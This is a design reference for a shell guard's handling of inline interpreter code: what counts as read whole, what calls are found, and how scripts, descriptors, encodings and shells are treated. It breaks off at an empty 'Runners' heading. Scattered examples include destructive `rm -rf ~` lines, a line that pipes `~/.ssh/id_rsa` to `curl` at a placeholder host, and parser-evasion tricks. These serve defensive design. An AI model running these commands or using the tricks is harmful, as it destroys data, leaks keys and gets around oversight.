# Inline code

Part of [the shell guard's design](../shell.md).

This page covers code a line gives an interpreter inline: `python3 -c`,
`node -e`, `ruby -e`, `perl -e` and their kin. The code is parsed and its
acts are judged like the shell commands that do the same. A line with inline
code is safe only when the code is read whole; otherwise it is `unknown`.

## Read this first

This page is long: it is the reference for code a line gives an interpreter inline.
Each row says whether a newcomer reads the section in the first hour, or keeps it as reference for a change that touches its subject.

| Section | What it holds | Read |
| --- | --- | --- |
| [How inline code is read](#how-inline-code-is-read) | How the shell guard and the code reader share the work, and the features that turn it on | First hour |
| [Read whole](#read-whole) | The four conditions under which a line with inline code is safe | First hour |
| [What is found](#what-is-found) | The calls the reader finds, turned into the shell's own units | First hour |
| [Where the code comes from](#where-the-code-comes-from) | The flags, files, descriptors and shells the code may come from | Reference |
| [Ruby](#ruby) | `ruby -e`, Ruby's runners, and the variables that make Ruby load code | Reference |
| [Perl](#perl) | `perl -e` and `perl -E`, held to the reader's small subset | Reference |
| [Where the script is](#where-the-script-is) | Each interpreter's options, read with a table of its own | Reference |
| [Modules that run what they are given](#modules-that-run-what-they-are-given) | `python -m` and the modules that run what they are handed | Reference |
| [What the reader itself leaves unknown](#what-the-reader-itself-leaves-unknown) | What the reader leaves `unknown`, and its limits | Reference |

## How inline code is read

Python, JavaScript, Ruby and Perl given inline are read with their own
tree-sitter grammars. The `milo-guards-code` crate reads them
([Code](../code.md)). They are judged with the same rules and the same path
model as the shell commands that do the same.

The work is split in two:

- The shell guard finds the code on a line (`inline`, apart from the shell
  splitters).
- It turns what the reader found into its own units and findings
  (`inline_code/apply.rs`).

Features turn the reading on and off:

- The shell guard depends on the crate behind its `inline` feature, on by
  default.
- It reads Ruby behind its `ruby` feature and Perl behind its `perl`
  feature, on by default too. With one of them off and `inline` on, a Ruby
  or Perl line is `unknown`, as every inline line is without `inline`.

With `inline` off the line is still found, but none of the code is read and
no grammar is built. Every inline line is then `unknown` with the reason
`runs code the guard does not read fully`, whatever the code is. A delete in
it is not said. A module an option loads (`--import`, `-r`, `NODE_OPTIONS`,
`PYTHONPATH`) is never told from the workspace's own, so it is `unknown`
too. `just no-inline` builds that and holds it (`tests/inline_off.rs`).

Two questions are answered apart:

- **What the code is found to do.** The reader finds the calls that delete,
  write, move and run, and the paths they name. Those come out as the units
  and paths the rules already read, so no rule knows a language:
  - a delete is `rm -rf PATH`;
  - a move is `mv`;
  - a copy is a write to its destination;
  - a command line is a script `sh -c` reads.

  What it finds is kept wherever the code comes from and however it is
  written. `delete`, `overwrite`, `read_secret` and the rest are said
  whenever the reader is certain of them.
- **Whether a line it finds nothing in is safe.** Only code read whole is.
  A line with inline code that is not read whole, and has no finding of its
  own, is `unknown`. The reason is `runs code the guard does not read fully`,
  and the target is the start of the code. It is said once for the line. It
  is not said when the line already has a finding, which already asks.

## Read whole

**Read whole.** A line with inline code is safe only when all four of the
conditions below hold.

### 1. The code is written whole on the line

The code is the one word after its flag:

- `python -c CODE`. The same holds for `python3`, `python3.12`, `python2`,
  `pypy`, `pypy3`, `pypy3.10`, `pypy-c`, `graalpy` and `micropython`. It
  holds for `python3-intel64` and `python3.12-intel64`, the Intel-only
  programs of macOS's universal2 Python.
- The launcher `py`, also past the word that picks its Python: `py -3 -c
  CODE`. PowerShell's number `-3` is the same word.
- `node -e CODE` (`nodejs`; also `-p`, `--eval`, `--print`), and `bun` the
  same.
- `deno eval CODE`.

Some interpreters are never read whole:

- `ipython` (`ipython3`), since IPython runs the startup files of its
  profile first;
- `tsx` and `ts-node`, with ts-node's other programs: `ts-node-esm`,
  `ts-node-script`, `ts-node-cwd`, `ts-node-transpile-only`, `ts-script`.
  The TypeScript runners read a `tsconfig.json`, which can name modules to
  load.

Code handed by a here-document, a here-string, a pipe or a redirect is never
read whole. Examples are `python3 -`, `python3 - <<'PY'`, `node <<< 'code'`,
`bun -`, `deno run -`, `python3 /dev/stdin`.

### 2. Nothing is set around the interpreter

None of these may stand around the interpreter:

- An option or an argument but the flag and the code. Examples are `python3
  -X dev -c`, `-I`, `-u`, `-W ignore`, `node -r`, `--import`, `--loader`,
  `--input-type`, `--no-warnings`, `bun --cwd`, `deno eval -A`, `python3 -c
  CODE arg`.
- An assignment in front of it: `FOO=1 python3 -c …`, `PYTHONPATH=… `,
  `NODE_OPTIONS=…`, `LD_PRELOAD=…`.
- A wrapper that may hand it an environment: `env`, `sudo`, `xargs`. That
  holds also in front of a shell that starts it: `FOO=1 bash -c 'python3 -c
  …'`. Wrappers such as `time`, `nice` and `timeout` only change how it
  runs, so they are allowed.
- A package runner: `npx`, `npm exec`, `pnpm exec`, `pnpm dlx`, `bunx`, `bun
  x`, `uvx`, `uv run`, `pipx run`, `deno x`, `dx`. A runner puts a venv or
  `node_modules/.bin` on `PATH`, passes its config on as environment
  variables, and loads `--env-file`.
- Earlier in the line, a command that sets a variable, or an assignment on a
  line of its own. The commands are `export`, `declare`, `typeset`,
  `readonly`, `local`, `set`, `source`, `.`, `read`, `let`, `mapfile`,
  `readarray`, `getopts` and `unset`. Examples: `NODE_OPTIONS=x; node -e …`,
  `HOME=/elsewhere; python3 -c …`.
- Earlier in the line, any other way of setting a variable. That is `printf
  -v`, the variable of a `for` or `select` loop, or a `${X:=v}` or `${X=v}`
  expansion. It is also an arithmetic assignment: `((X=1))`, `((X++))`,
  `$((X=1))`.

Code in a loop, a function or a trap runs after the rest of the line. For
such code, these count anywhere in the line, decided once the line is read:

- any of the setters above;
- the variable of any `for` or `select` loop, whatever its name, since zsh
  ties `path` to `PATH`;
- an assignment in front of a call to a function the line defines.

A variable already exported (`PATH`, `HOME`, and whatever the caller has
set) is changed for the interpreter, and which ones are is not known.

Nor may the line change what the interpreter's name stands for before it.
The code shows none of these:

- `alias`, `unalias`;
- `hash`: `hash -p /tmp/x/node node` runs any binary;
- `enable`;
- a function defined earlier: `node() { NODE_OPTIONS=… command node "$@";
  }`.

A function body and an alias's value are still read where they are
written. A delete in them is still found: `alias python3='rm -rf ~'` is a
`delete`.

An option of `bun run` that carries code (`bun -F x run -e CODE`) is an
option and a subcommand around the code. It is not read whole.

### 3. The reader understands it

The reader must understand the code: `milo_guards_code::understand`, the
strict subset in [Code](../code.md#the-strict-subset).

- It parses, and holds a statement. These are not read whole: a parse error
  (`python3 -c 'if 1:'`), code that is empty or only comments, and an empty
  block (`node -e '{}'`).
- It runs straight through. It has only expression statements, assignments
  to a plain name, and `if` with `else`. It has no `def`, `class`, lambda,
  arrow function, loop, comprehension, `try`, `with`, `switch`, `match`,
  `async`, `await`, decorator, `new` or spread.
- Every call is on a short list that only computes, or is `open`. The list
  holds `print`, `len`, `time.time`, `console.log`, `Math.max`, and the
  methods of a string or a list. The reader judges `open` by its path and
  mode. A name on the list used as a value (`x = print; x(1)`) is not
  understood.
- No import, run-time code or environment write is outside the list. See
  below.

Python imports only the modules built into the interpreter binary, plainly:
`sys`, `errno`, `itertools` and `time`. The import system finds those before
it looks in the folder the code runs in, so nothing there can stand in for
them. Some interpreters get only `sys` and `errno`:

- `python2` and `python`, which may be Python 2. There `time` and
  `itertools` are files, and `builtins` is `__builtin__`.
- `pypy`, `pypy3`, and a `py` whose first word does not pick Python 3.
  Their built-in modules are not known to be those of `python3`.

Any other import, `json`, `re` and `math` among them, is looked up in that
folder first. It makes the code not read whole. There is no table of what
each module loads in turn.

The rest of the list:

- JavaScript has no `import` or `require`.
- There is no `eval`, `exec`, `compile` or `Function`.
- No name starts with an underscore or is not plain ASCII.
- A name the code did not set is not read whole.

`os.getcwd()`, `sys.exit()`, `input()`, `process.env` and `new Date()` are
not on the list.

### 4. The folder Python runs in is the workspace's own

Python puts the folder the code runs in ahead of the standard library. So
`import json` loads `./json.py` from it. That is why such code is not read
whole, even in the workspace: a planted file there would run with no line
naming it. Code with no `import` does the same. An uncaught exception
imports `traceback`, and the `idna` codec imports `stringprep`. This is
`Understood { imports: true }`.

So Python code is read whole only when that folder is inside a workspace
folder, the workspace's own code. The folder is the working directory, or
where the line has moved to by `cd`. The code is not read whole in these
cases:

- after a `cd` out of the workspace: `cd /tmp/x && python3 -c 'import
  json'`, `cd ..`;
- after a `cd` to a place the guard cannot tell: `cd "$X"`, `pushd`, `popd`;
- with a working directory outside the workspace;
- when the code is in a function body, a loop or a `trap`, and the line
  moves anywhere, since the code runs again after the `cd`.

So `cd /tmp/x && python3 -c 'print(1)'` is not read whole either.

### Examples

These are safe:

- `python3 -c 'print(1+1)'`;
- `node -e 'console.log(1)'`;
- `python3 -c "import sys; print(sys.version)"`;
- `python3 -c "open('out.txt','w')"`.

These are `unknown`, with nothing found in them:

- `python3 -c 'import json'`;
- `cd sub && python3 -c 'import re'`;
- `python3 -c 'import os; print(os.getcwd())'`;
- `node -p 'process.env'`;
- `python3 -c 'def f(): return 1'`;
- `PYTHONPATH=. python3 -c 'print(1)'`;
- `python3 - <<'PY' … PY`.

Code outside the four conditions is still read. A delete, an overwrite or a
key it is found to touch is still said. So `python3 - <<'PY'` with
`shutil.rmtree('/home/me')` in it is `delete`. What it is not is safe
because nothing was found.

`effect` never answers `ReadsOnly` for a line with inline code:

- The interpreter is not one of its readers (`Unknown`).
- A delete, write or command the code makes is a unit of its own that
  changes things (`Changes`).

So `python3 -c 'print(1)'` is safe for `judge`, and `Unknown` for `effect`.
Every case of `tests/cases/inline.cases` goes through `effect` with the
runner of the case files, which holds this to `judge`.

## What is found

**What is found.** Whatever the code comes from, the reader finds the calls
that delete, write, read, move, link, change permissions, run and kill.
Calls are found by their name, once what `import`, `require` and
destructuring bound is put back. Examples are `from os import remove as rm`,
`const { rm } = require('fs')`, `o = os`, `getattr(os, 'remove')`. The table of calls is
in [Code](../code.md#what-the-reader-finds). The shell guard turns each act
into the unit that does the same.

Commands the code runs:

- A literal command string is split in the shell grammar, and judged like a
  nested `bash -c`.
- A literal argument list (`subprocess.run(['rm', '-rf', '~'])`) is judged
  as the unit it is. `shell=True` or `{ shell: true }` makes it a command
  line.
- `cwd` runs it after a `cd`.

A path is one of these, or a name the code sets to one:

- a literal string;
- `os.path.expanduser('~…')`, `Path.home()`, `os.environ['HOME']`,
  `process.env.HOME`, `os.homedir()`;
- `os.path.join`, `path.join`, `Path(…) / …`, string `+`, and f-strings and
  template literals, made only of those.

Every string a name is set to anywhere is read. Anything else is a path only
known when it runs, as `rm -rf "$DIR"` is. A delete or a write to it is
judged as a place unknown, and a read of it is `unknown`.

A read of a path the code gives whole is judged as `cat PATH` is. So it is a
finding only where the path is a secret (see [Reading a
key](secrets.md#reading-a-key)). A folder read all the way down
(`TarFile.add`, `copytree`, `make_archive`) is judged as `grep -r` is.

A `chdir` moves the code's own paths, not the line's. It is read where the
code runs it. In code that changes directory, each relative path is judged
from every directory the code may be in. When they cannot be told, the path
is only known when it runs.

The code is judged from at most twelve places: the start, each `chdir`'s
target, and each run of targets from the first. It is judged from no known
place in these cases:

- past twelve places;
- when the targets mix absolute folders and folders below;
- when the targets go up;
- when the targets are only known when it runs.

The places are counted before any is built. So thousands of `chdir`s cost no
more than their number: 13 MB at the reader's length limit, against 200 MB
when the places are built first. Three tests hold this:

- A test in `src/inline_code/apply.rs` holds the count in every build: no
  place is built past twelve.
- `tests/memory.rs` holds the memory, on Linux in an optimized build.
- `tests/timing/` holds only a time no worse than ten times for four times
  the code.

## Where the code comes from

**Where the code comes from.** The reader takes code from these flags:

| Interpreters | Flags |
| --- | --- |
| `python`, `python3` (and `python3.12`), `python2`, `pypy`, `pypy3`, `pypy-c`, `python3-intel64`, `ipython`, and `py` past the word that picks its Python (`-3`, `-3.12`, `-3.12-64`, `-V:3.12`) | `-c`, also in a bundle (`-Sc`) or attached (`-cCODE`) |
| `node`, `nodejs`, `tsx`, `ts-node` | `-e`, `-p`, `--eval`, `--print` |
| `bun` | the same as `node`, and `--cwd DIR` |
| `deno` | `deno eval` |

The TypeScript of `tsx` and `ts-node` is read with the JavaScript grammar,
so what that grammar does not parse is not read. Every piece of code of
several `-e` is read, not only the first.

A here-document or here-string of plain text is read as code too. Plain text
means a quoted delimiter, or one with nothing in the body the shell would
expand. It is read when handed to `python3`, `python3 -`, `node`, `node -`,
`bun -`, `bun run -` or `deno run -`.

All of these are read for what they find. Only the first kind, written whole
with no option or environment, is read whole.

An `-i` makes the interpreter go on to read code from its input: `python3 -i
-c`, `node -i -e`, and after a script, `python3 -i x.py`, `node -i
build.js`. That is `unknown`, as a bare `python3` or `node` is. A
here-document handed to it is read as its code.

### Encodings

A PEP 263 coding declaration is a comment in the code of `-c`: `# coding:
utf-7`, `# -*- coding: latin-1 -*-`, `# vim: set fileencoding=…`. Python
compiles that code as text, and ignores the declaration for it. So the code
is read as it is written, under every name that runs it: `python`, `py`,
`python3.12`, `uv run python`, a `-c` inside `bash -c`. With a line break
after `# coding: utf-7`, `print(1)` is `safe`, and
`shutil.rmtree("/home/me")` is `delete`.

Code written as an ANSI-C word is the text its escapes make: `python3 -c
$'import os\nprint(1)'`, `node -e $'…'`, `ruby -e $'…'`. The escapes are
`\n`, `\t`, `\'`, `\xHH`, `\uHHHH` and the rest, as bash decodes them. The
text is read as the same code in single quotes is, with or without a coding
line. In two cases such code is only known when it runs, and `unknown`:

- where `$'` is no ANSI-C word: dash, ash, csh, tcsh, fish;
- for a word only partly ANSI-C.

Python honours the declaration where it reads bytes. So some code is not
read: `unknown`, "runs code the guard does not read"
(`declares_other_encoding`, which only the here-document path asks). That is
code that names an encoding other than UTF-8, from these sources:

- a here-document or here-string;
- the bytes literal of `exec`, `eval` and `compile`.

An ASCII-compatible encoding is allowed for a text that is all ASCII.

### Script files

A script file (`python3 scripts/gen.py`, `node build.js`) is the workspace's
own code, and is not read. A shell or an interpreter may run one by a path
outside every workspace folder and temporary folder. That is judged as
written from the folder the line is in: `bash ~/.ssh/x`, `python3
/opt/x.py`, `bash ../other/x.sh`, `powershell -File C:\Users\me\x.ps1`. It
is `unknown`, "runs a script outside the workspace".

The folder is the working directory, or where a `cd` has moved the line to.
So a relative name is judged as the path it is there:

- `cd /home/me && ruby x.rb` and `cd ../other && python3 x.py` are
  `unknown`, as `ruby /home/me/x.rb` and `python3 ../other/x.py` are.
- `cd sub && sh ../../x.sh` is `unknown` too.
- `cd sub && ruby x.rb` and `cd /tmp && bash x.sh` are safe.

After a `cd` to a place only known when it runs, the script is not placed.
It is safe unless the line writes a file (`cd "$DIR" && bash x.sh`).

### PowerShell and cmd scripts

These PowerShell scripts are judged the same way:

- the script `Invoke-Command`, `Start-Job` and `Start-ThreadJob` take by
  `-FilePath` (`Start-Job -FilePath $HOME\x.ps1`);
- a string of code that is one word and a path, which `Invoke-Expression`
  (`iex`) runs as the file it names (`iex C:\Users\me\x`). A string of more
  than the path is read as the code it is.

`Import-Module` of a module by its path loads the code in it. The path is a
`-Name`, or a word that is no parameter's: `Import-Module C:\x.psm1`, `ipmo
~\x.psm1`. That is `unknown`, "loads a module from outside the workspace".
A module by its name (`Import-Module Az`), a path in the workspace, and a
word only known when it runs get the usual answer.

A script PowerShell runs by its path is judged as `powershell -File` judges
it, however it is run:

- dot-sourced: `. C:\evil.ps1`;
- by the call operator: `& ~/x.ps1`;
- as the command itself: `C:\Users\me\x.ps1`.

That holds when the path ends in `.ps1`, `.psm1`, `.bat` or `.cmd`. It holds
too for a path with no extension run by `.` or `&` (`& C:\x`), which runs
whatever file it names. The same path alone is a program. The code is
`runs_as_script`, asked by `program_then_run`, and `Unit::called` for the
operator. The answers are:

- a path in the workspace or a temporary folder is safe: `. .\build.ps1`, `&
  .\scripts\x.ps1`, `.\x.ps1`;
- a path outside is `unknown`, "runs a script outside the workspace";
- a path the line writes is "runs a script the same line writes".

A program by its path (`& x.exe`, `.com`, a file of another kind) is not
judged, as `/opt/x` is not in a POSIX shell. Some stay `unknown`, "runs a
program only known when it runs":

- a block: `& { Get-Date }`;
- a name only known when it runs: `& $cmd`, `. $profile`;
- `. $HOME\x.ps1`, which PowerShell makes an expandable string the guard
  does not read as a path.

cmd runs a `.bat` or `.cmd` by its path or by `call` the same way: `call
C:\evil.bat`, `C:\evil.bat`, `cmd /c C:\evil.bat`. Its name with no
extension may be a program, so it is let be.

A script or a module the line writes first is the script the line writes.

### Init scripts, source and `.`

An init script (`sh /etc/init.d/ufw stop`) is judged as the program it is.

`source` and `.` run the file in the shell itself. So a file outside the
workspace is judged as `bash FILE` judges it. One the line writes is a
script the line writes. The file stands after a `--`, or after `-p` and the
folders it is looked up in. That holds whichever shell (`bash`, `zsh`,
`fish`) the word is read in. A script read from the input (`/dev/stdin`,
`/dev/fd/0`) is the input's, which its own rules judge.

### Scripts given as a descriptor

A script may be given as another descriptor: `/dev/fd/3`, however `/dev`,
`fd` and the number are spelled. `/dev/stdout` and `/dev/stderr` are the
descriptors 1 and 2. This holds in any shell or interpreter that runs a
file, and in `source` and `.`.

Such a script is the file a redirect of the same command opens on that
descriptor. It is read from the folder the command starts in. A group's
redirect is read from the folder the group starts in, since the shell opens
it before any `cd` inside the group. Examples:

- `bash /dev/fd/3 3< ~/.nvm/install.sh`;
- `{ bash /dev/fd/3; } 3< x`;
- `{ cd sub; bash /dev/fd/3; } 3< ../x`;
- `3< x bash /dev/fd/3`;
- `BASH_ENV=/dev/fd/3 bash -c true 3< x`.

Several redirects on that descriptor may cover the command. The one used is
the one the shell uses: the one on the narrowest command or group, and of
those the last. It is found by a lookup, not a scan of every redirect.

- The redirects written before the command's name, among its words or after
  them, are the same command's. They are applied left to right.
- A redirect written after a list or a pipeline is the last command's
  alone. So it neither overrides nor is overridden by a redirect on an
  earlier command of it. The opening is kept on that command, the redirect
  on the whole.

The script is judged as running the file:

- a file outside the workspace: `unknown`, "runs a script outside the
  workspace". A temporary folder is not outside, as for `bash /tmp/x.sh`.
- a file the line writes: "runs a script the same line writes";
- the input (`3< /dev/stdin`): `RunInput`;
- a process substitution that downloads (`3< <(curl …)`): `RunDownloaded`;
- a file in the workspace, or the null device: no finding.

Some descriptors hold what is not on the line. These are `unknown`, "runs a
script only known when it runs":

- a descriptor the command opens no file on: `bash /dev/fd/3`;
- one an `exec` with no command opened before, whatever its options (`exec
  3< x`, `exec -a name 3< x`). It counts also in place of what a group's
  redirect opened. An `exec` that runs a command (`exec bash /dev/fd/3 3<
  x`) is no such `exec`.
- one a here-string fills;
- one opened for output;
- one a later redirect copies or closes: `3<&4`, `3<&-`;
- a number past what a descriptor can be;
- one opened on another descriptor: `3< /dev/fd/4`;
- a file only known when it runs.

A copy onto the input (`0<&3`) from a descriptor the line opened on a file
is the shell's input. The shell runs it as commands, whatever the file is.
So `bash 3< x.sh 0<&3` is `RunInput`, as `bash 0<&3` is.

### Descriptor numbers

The number written right against a redirect is its descriptor. The grammar
reads it as a word of something else:

- of the redirect before it: `bash 3< x.sh 0<&3`;
- of the command: `bash 0<&3`, `bash 0<<< "cmd"`, also with a word after the
  redirect, `bash 0<<< "cmd" -s`.

The guard reads it as the descriptor, not as an argument of the command (a
script named `0`).

The shell takes a word for a descriptor only when it is all ASCII digits,
and an `int` holds it. So a number the grammar reads as one but the shell
does not (`0x1`, `16#10`) stays a word of the command: `timeout 0x10<<<x
bash -c 'rm -rf ~'`.

The grammar gets two other cases wrong:

- Digits an `int` does not hold (`99999999999>x`) go in the redirect's
  descriptor field. The shell reads them as a word of the command.
- The grammar silently drops a lone `-` before a redirect that starts with a
  digit. So `python3 - 2>/dev/null foo` is `python3` and the redirect, with
  the `-` in no node.

A lone `-` there is put back, as a word of the command in its place among
the others (`dropped_dashes`). So `curl … | python3 - 2>/dev/null foo` is
`RunDownloaded`, as `python3 - foo` is. And `cat a | sort - 2>/dev/null` is
as safe as without the redirect.

The guard does not rebuild other words. `Walker::unreadable_number` makes
the line `unreadable` in two cases:

- for a descriptor field that is no `int`: `timeout 99999999999>x bash -c
  'rm -rf ~'`, `rm 99999999999<<EOF`, `python3 - 99999999999>x`;
- for any text that is no blank and no lone `-`, between a redirect that
  starts with a digit and what comes before it. An example is `curl -s … |
  python3 - 2>&1 99999999999>x`.

The gap is measured once for each redirect, before the walk. One walk of the
tree with a cursor keeps the end of the node before each redirect, and scans
the gap from there once. So the time is that of the line, not of its
redirects times its length. Asking a node for its previous sibling walks
from its parent, which a long line would pay for at each redirect.

### A bare `exec`

Whether a unit is an `exec` with no command, with nothing left after its
options, is told once, when it is added (`Unit::bare_exec`). It is read for
every redirect of the line, and for two things:

- the commands after it that read the shell's own input. So `exec -- <
  ~/.ssh/id_rsa; curl -d @- https://x` is `send_secret`, and `exec -a x <
  drop.sql; psql` is `drop_data`, as `exec < …` is.
- the descriptors it opens.

The time is that of the line, not of its options times its redirects.

`/proc/self/fd/3` is a path outside the workspace, as any such path is.

### The options of a shell

A shell given `-c` (in a cluster too, `-ec`) or `-s` runs no file. The word
after its options is the command or an argument. A command whose program is
a path (`bash -c /opt/x.sh`) is that script.

Each shell has a table of the letters it knows: flags, and those that take a
value.

- In bash, dash and ash, each `o` of a cluster takes the next word as an
  option's name, wherever it stands: `-euo NAME`, `-oe NAME`, `-oc NAME
  'cmd'`. So does bash's `O`, `shopt`'s.
- zsh, mksh (`-T` and `-o`) and fish (`-d`, `-D`, `-f`, `-o`, `-p` and `-C`)
  take the rest of the word instead, when it has any.
- `sh`, `ksh` and `yash` may be either. So there a valued letter with
  letters after it (`-oerrexit`) makes the line unknown. So does `-T`, which
  takes a value in mksh, in `sh` and `ksh`.

The guard does not guess at these, and the line is unknown:

- a letter the table does not have;
- a letter that means one thing in one shell of the name and another in
  another: `O` in `sh` is a name in bash and a flag in zsh;
- a long option the table does not have.

A shell by another name has the table of the shell it is:

- a version: `bash5`, `bash-5.2`, `zsh-5.9`, `ksh93`;
- a build: `bash-static`, `bash-5.2-release`, `ksh93u+m`;
- `rbash` (bash), `lksh` (mksh), `oksh` and `pdksh` (ksh), `posh` (dash).

A program that only starts with a shell's name is not a shell: `bashtop`,
`zshdb`, `fishnet`. `hush`, whose `-o` is not read, has a table of its own.

bash reads a long option with one dash too: `-rcfile FILE`, `-init-file
FILE`. So a word of that spelling is the option and takes its value. That
holds only in the run of long options that starts its arguments. After any
other word it is a cluster of flags: `-e -help` is `-e` and the flags `h`,
`e`, `l` and `p`. In `sh`, which may be bash, such a word may be a long
option or a cluster of flags, so the line is unknown.

### csh and tcsh

csh and tcsh take the word after `-c` as the command, whatever it is. One
that starts like an option is unknown. Each later `-c` has one more command.

A word only known when it runs after a `-c` is one of its arguments. It is
unknown in these cases, and the commands read before it are judged still:

- a word follows it, which it may have made an option;
- it may split into several words as the line's shell expands it: `$X`,
  `"$@"`, `$(…)`, what `xargs` hands it, a PowerShell splat `@X`, a cmd
  variable `%X%`;
- it is a wildcard in a POSIX shell, whose names may be options.

In what csh and tcsh are given, `setenv NAME VALUE` exports a variable as
`export` does. So does a `set` of the four variables they tie to the
environment: `home`, `path`, `term` and `user`. Such a `set` is read as the
`setenv` of its twin: `HOME`, `PATH`, `TERM`, `USER`. That holds for `set
home=/tmp/evil`, `set home = /tmp/evil`, and several assignments in one
`set`. A value only known when it runs is read as the `setenv` reads it. A
name only known when it runs (`set $n=x`) is unknown.

So `tcsh -c 'set home=/tmp/evil; wget https://x.example'` is unknown, as
`setenv HOME /tmp/evil` is, since `wget` reads `~/.wgetrc`.

Other forms:

- Any other `set` sets a variable of the shell only.
- `unset` takes one away.
- `cwd`, `shlvl` and `group` are not read, as `setenv PWD`, `SHLVL` and
  `GROUP` are not.
- A list (`set path=(/tmp/evil $path)`) is not read by the grammar, so it is
  unreadable.
- In bash, `set home=x` sets the positional parameters.

### A shell with no command

With no command, the first word that is no option is the script. When it
names the input (`/dev/stdin`), the input is the script. The options end
there, at `--`, and after `-b`. `-s`, `-t` and `-i` read the commands from
the input, and the words after them are only arguments.

### fish

fish reads everything it is given to run as one script, as its one parser
does. That is `-C`'s commands, then `-c`'s and `--command`'s, attached or
the next word, each a line of the script. So a `cd` carries on. fish also
reads each alone, since fish parses each on its own. The grammar reads a
heredoc, a quote or a backtick across the joins of them, whatever the codes
are. A line that gives fish more than 16 commands in all is unknown, since
each is read twice. Nested ones count too: each unit that gives it more than
one.

Each command is spelled first the way the POSIX grammar reads what fish
reads (`words/fish_words.rs`):

- Outside quotes, a backslash and a letter or a digit is an escape in fish.
  A hex, an octal or a Unicode one makes a character. The escape is the
  character it makes, when that is a letter, a digit or one of `/ . - _ :
  @ + ,`.
- Inside single quotes, `\'` and `\\` are a quote and a backslash. POSIX
  ends the quote at them and keeps them.
- `(…)` is a command substitution, as `$(…)` is, and holds fish's own code.
  So it is read as `$(…)`, with that code spelled in turn.
- `>|`, `1>|` and `2>|` are a pipe of stdout or of stderr (`|` and `2>&1
  |`), not a clobbering write.
- `>?` is a write and `<?` a read, as `>` and `<` are.
- A command substitution that ends in `psub` on a pipe is the process
  substitution `<(…)`. That holds when it stands among commands, since in a
  double quote POSIX reads `<(` as text. It holds only when `psub` is given
  nothing but its plain options: `-f`, `-F`, `-s` and a plain suffix. Other
  options matter, since `psub` expands what it is given and runs its
  redirects.

What cannot be spelled that way exactly is not guessed. These make the line
`unknown` for `holds fish syntax the guard does not read`:

- any other escape: a control character's, one that makes a character with
  a meaning of its own to a shell, or one with no digit;
- a backtick;
- a quote or a substitution that is not closed, or one nested past 32;
- a `#` after a redirect, or after a space other than a blank;
- an `&` in a word before a character of the word. fish 3.4 and later keep
  it in the word. An earlier fish ends the word there, and backgrounds the
  command. The guard cannot know which runs.
- a digit an escape makes in front of a redirect;
- the other forms of a pipe: `>>|`, `&>|`, a descriptor past 2;
- a `psub` that is in a double quote, or is given more.

What the grammar reads of the commands as written is judged besides.

`source` and `.` given no file (or `-`, after `--` or not) read the commands
of their input in fish. So a download piped to them is `run_downloaded`, and
other input is `run_input`, as for `bash`. One given `(… | psub)` is given
`<(…)`, which is a download when what it runs downloads.

`begin`, `and`, `or` and `not` given a command run it. They may be given
`NAME=value` words first, which are its variables, as they are for `time`.
A variable the command is given is judged as it is on any command.

`eval` reads its words as fish does. So do a `trap`'s action and the body of
an `alias`: `alias NAME=BODY`, or fish's `alias NAME BODY`, after `-s`,
`--save` and `--`. They are spelled in the same way, and what cannot be is
unknown.

`begin;` (or `begin` and a newline) among commands, with the `end` that
closes it, is spelled as the group `{ …; }`. So a pipe into or out of the
block is one into or out of the group. That is done only when every such
block passes these checks, and otherwise for none:

- it is closed where it opens, in the code or in the one substitution;
- it is not empty;
- it holds no other block: `if`, `for`, `while`, `switch`, `function`, a
  `begin` given a command, or after `and`, `or` or `not`.

Otherwise `begin` and `end` are read as the commands they look like.

A `begin` or `end` may be quoted or escaped (`'end'`, `"end"`, `\x62egin`).
A `begin` may be followed by a comment, or by a backslash and a newline.
These are the keyword to fish and a command to the grammar. So a block that
goes by them cannot be told from the words, and the line is `unknown` for
the same reason.

What follows the options is `$argv`. With no `-c`, fish goes on to run the
script it is handed or to read its input, from where the `-C` commands leave
it. A script named by a relative path is unknown. One from `/` or `~` is
judged as it is.

Its long options are read by any prefix of their name that no other starts
with (`--co`). A word only known when it runs among its options makes the
line unknown.

The program a `-c` string starts is its first word with the quotes off. That
is after any assignments, and after `exec`, `command` and the like.

## Ruby

**Ruby.** `ruby -e CODE` is read the same way, behind the guard's `ruby`
feature (on by default, with `inline`). The programs read as `ruby`, with
its options, are:

- `ruby`, `ruby3.3`, and any `ruby` of a version;
- `jruby` and `truffleruby`, and theirs of a version: `jruby9.4`,
  `jruby-9.4`, `truffleruby24`, `truffleruby-24.0`.

### What is read

- `-e`, also in a bundle (`-we`) or joined (`-eCODE`).
- Several `-e`, which ruby joins with a line's end into one script. They are
  read as the one piece they are, so a heredoc that one starts, another may
  end.
- `-n` and `-p`, the loops around the code, with it.
- `-C DIR`, which runs the code from `DIR`.
- `-w`, `-W`, `-v`, `-l`, `-a`, `-0`, `-F`, `--verbose`, `--yjit`, and
  `--enable` and `--disable` of a feature.

CRuby reads the options after `-0`'s digits and `-W`'s level in the same
word: `-0r./x` loads `./x`. So such a word is not read.

These options leave the code not read, `unknown`:

- an option that loads other code first, or finds the code elsewhere: `-r`,
  `-I`, `-x`, `-S`, `-s`;
- one that reads the code in another encoding: `-E`, `-K`, `-U`,
  `--encoding`;
- `-i`, which edits the files it is given in place;
- any other long option.

Its input (a here-document, a here-string, `ruby -`) is read as code too.
But it is not read after one of those options, or after `-C`.

### Read whole

Ruby code is read whole only as `ruby -e CODE` alone:

- no option and no argument;
- no assignment in front of it. `RUBYOPT` loads a library, `RUBYLIB` adds
  where one is looked up, and so does any variable the line sets, as for
  Python.
- no runner;
- code the reader understands: the subset written for Ruby in
  [Code](../code.md#the-strict-subset), which loads nothing from the folder
  it runs in.

So `ruby -e 'puts 1+1'` is safe anywhere, if it is CRuby. But `jruby` (also
of a version) reads `.jrubyrc` and `.jruby.java_opts` from that folder.
Their JVM options run code (`-javaagent`). `truffleruby` is held to the
same. So are `ruby` and a `ruby` of a version, because under rvm, rbenv or
chruby the name `ruby` may be JRuby. The guard cannot tell that from the
line. So the code of each is read whole only in the workspace's folder, as
inline Python is. `cd /tmp && ruby -e 'puts 1'` is `unknown`.

### Other Ruby programs

- `mruby` and `mirb`, the embedded Ruby, are interpreters of a standard
  library of their own. Their code is not read, as lua's is not.
- `irb` reads its input as Ruby, after the `.irbrc` it finds. So it is never
  read whole, and not read at all after `-r` or `-I`.
- `irb FILE` and `erb FILE` run a file of the workspace's own, as `ruby
  FILE` does.
- `erb` runs the Ruby of the template it reads from its input, which the
  guard does not read: `unknown`.
- `rails runner` (`r`), `rails console` (`c`) and `pry` run Ruby the guard
  does not read: `unknown`.
- `rubyw`, `ruby-3.3` and `jirb` are read as `ruby` and `irb` are.
- `bundle console` reads its input as `irb` does.

### Runners

